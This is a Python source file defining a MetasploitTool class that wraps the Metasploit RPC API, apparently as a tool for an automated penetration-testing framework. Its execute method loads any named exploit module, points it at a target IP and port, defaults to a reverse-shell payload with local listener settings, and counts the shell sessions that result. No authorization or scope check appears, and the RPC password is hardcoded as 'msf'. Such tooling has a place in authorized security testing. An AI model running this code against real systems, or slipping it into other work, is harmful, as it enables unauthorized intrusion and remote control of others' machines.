from pymetasploit3.msfrpc import MsfRpcClient
import time
import logging
from src.tools.base import Tool, ToolResult

class MetasploitTool(Tool):
    """Metasploit framework RPC wrapper"""
    
    def __init__(self, rpc_host: str = '127.0.0.1', rpc_port: int = 55553,
                 rpc_password: str = 'msf', timeout: int = 60):
        super().__init__(name="metasploit_exploit", description="Metasploit exploitation tool")
        self.rpc_host = rpc_host
        self.rpc_port = rpc_port
        self.rpc_password = rpc_password
        self.timeout = timeout
        self.client = None
        self.logger = logging.getLogger(__name__)
    
    def _connect(self):
        """Establish RPC connection"""
        if self.client is None:
            try:
                self.client = MsfRpcClient(
                    self.rpc_password,
                    server=self.rpc_host,
                    port=self.rpc_port
                )
                self.logger.info("Connected to Metasploit RPC")
            except Exception as e:
                self.logger.error(f"Failed to connect to Metasploit: {e}")
                raise
    
    def execute(self, **kwargs) -> ToolResult:
        """
        Execute Metasploit exploit
        
        Params:
            module: Exploit module path (e.g., exploit/multi/http/struts2_content_type_ognl)
            target: Target IP
            port: Target port
            payload: Payload to use (optional, defaults to generic/shell_reverse_tcp)
            lhost: Local host for reverse shell (optional)
            lport: Local port for reverse shell (optional)
        
        Returns:
            ToolResult with session info or error
        """
        start_time = time.time()
        params = kwargs
        
        if not self.validate_params(**params):
            return ToolResult(
                success=False,
                output="",
                error="Invalid parameters: module, target, port required",
                metadata={
                    "execution_time": 0,
                    "tool_name": "metasploit_exploit"
                }
            )
        
        try:
            self._connect()
            
            module_path = params['module']
            target = params['target']
            port = params['port']
            payload = params.get('payload', 'generic/shell_reverse_tcp')
            
            # Load exploit module
            exploit = self.client.modules.use('exploit', module_path)
            
            # Set required options
            exploit['RHOSTS'] = target
            exploit['RPORT'] = int(port)
            exploit['PAYLOAD'] = payload
            
            # Set payload options
            if 'lhost' in params:
                exploit['LHOST'] = params['lhost']
            if 'lport' in params:
                exploit['LPORT'] = params['lport']
            
            self.logger.info(f"Executing exploit: {module_path} against {target}:{port}")
            
            # Execute exploit
            result = exploit.execute()
            
            # Wait for session establishment
            time.sleep(10)
            
            # Check for sessions
            sessions = self.client.sessions.list
            session_count = len(sessions)
            
            execution_time = time.time() - start_time
            
            output = f"Exploit executed. Sessions: {session_count}\n"
            if session_count > 0:
                output += f"Session IDs: {list(sessions.keys())}\n"
            
            return ToolResult(
                success=session_count > 0,
                output=output,
                error=None if session_count > 0 else "No session established",
                metadata={
                    "execution_time": execution_time,
                    "tool_name": "metasploit_exploit"
                }
            )
        
        except Exception as e:
            self.logger.error(f"Metasploit exploit failed: {e}")
            return ToolResult(
                success=False,
                output="",
                error=str(e),
                metadata={
                    "execution_time": time.time() - start_time,
                    "tool_name": "metasploit_exploit"
                }
            )
    
    def validate_params(self, **kwargs) -> bool:
        """Validate required parameters"""
        params = kwargs
        required = ['module', 'target', 'port']
        return all(param in params for param in required)
    
    def check_module(self, module_path: str) -> bool:
        """Check if module exists (for dry-run validation)"""
        try:
            self._connect()
            # Try to load module
            self.client.modules.use('exploit', module_path)
            return True
        except:
            return False
